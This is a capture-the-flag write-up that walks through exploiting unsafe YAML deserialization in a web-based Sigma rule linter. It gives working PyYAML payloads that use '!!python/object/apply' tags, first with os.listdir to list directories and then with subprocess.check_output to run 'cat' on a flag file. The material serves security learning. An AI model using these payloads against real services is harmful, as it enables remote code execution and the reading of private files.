# **Sigma Linter CTF Exploitation Write-up**

### **Challenge Overview**

* **Title:** Sigma Linter
* **Type:** Web-based CTF challenge
* **Goal:** Extract the hidden flag from the backend Sigma Linter.
* **Observation:** The web interface allows submission of Sigma detection rules (YAML), which are validated against a schema.

---

## **Step 1: Recon — Understanding the Linter**

1. Open the web interface and inspect the editor.
2. A default rule exists:

```yaml
title: Suspicious Process Execution
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image: '*\\cmd.exe'
    CommandLine: '* /c *'
  condition: selection
level: medium
description: Detects suspicious command execution
author: Security Team
```

3. The “Lint Rule” button submits the YAML to `/lint` via POST with JSON:

```json
{
  "yaml_content": "<your YAML>",
  "method": "s2"
}
```

4. The backend responds with:

```json
{
  "error_type": "none",
  "formatted_code": "...",
  "reasons": ["valid"],
  "result": true
}
```

* `formatted_code` shows **the processed YAML**, allowing information leakage.

---

## **Step 2: Testing YAML Parsing**

* Submitted a minimal YAML to check backend parsing:

```yaml
title: Test
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image: '*'
  condition: selection
level: low
```

* Response: `result: true`, `formatted_code` returned a pretty-printed version.
* Confirms **backend parses YAML** and returns JSON — good for testing deserialization.

---

## **Step 3: Confirming Unsafe Deserialization**

* Attempted to inject a Python object using YAML tag:

```yaml
title: !!python/object/apply:print ["HelloCTF"]
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image: '*'
  condition: selection
level: low
description: Testing deserialization
```

* Error observed: `"None is not of type 'string'"`
* **Insight:** Fields like `title` must be string. Payloads must go in list/object fields like `detection.selection.Image`.

---

## **Step 4: Recon — List Filesystem**

* Used `os.listdir` to explore directories:

```yaml
detection:
  selection:
    Image: !!python/object/apply:os.listdir ["/"]
```

* Response returned top-level directories:

```
mnt, home, lib, run, bin, dev, usr, root, etc, lib64, proc, boot, media, sbin, var, opt, srv, sys, tmp, .dockerenv, app
```

* Confirms **arbitrary code execution** and reveals potential flag location: `/app`.

---

## **Step 5: Reading the Flag**

* Directly opening `/app/flag.txt` caused:

```
cannot pickle '_io.TextIOWrapper' object
```

* Reason: `open()` returns a file object; backend cannot serialize it.

* Using `getattr(..., read)` failed because it returned a **method object**, not a string.

* Final working approach used `subprocess.check_output`:

```yaml
title: Safe Test
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image: !!python/object/apply:subprocess.check_output
      args: [["cat", "/app/flag.txt"]]
  condition: selection
level: low
description: Reading the flag
```

* `formatted_code` returned **flag contents**.




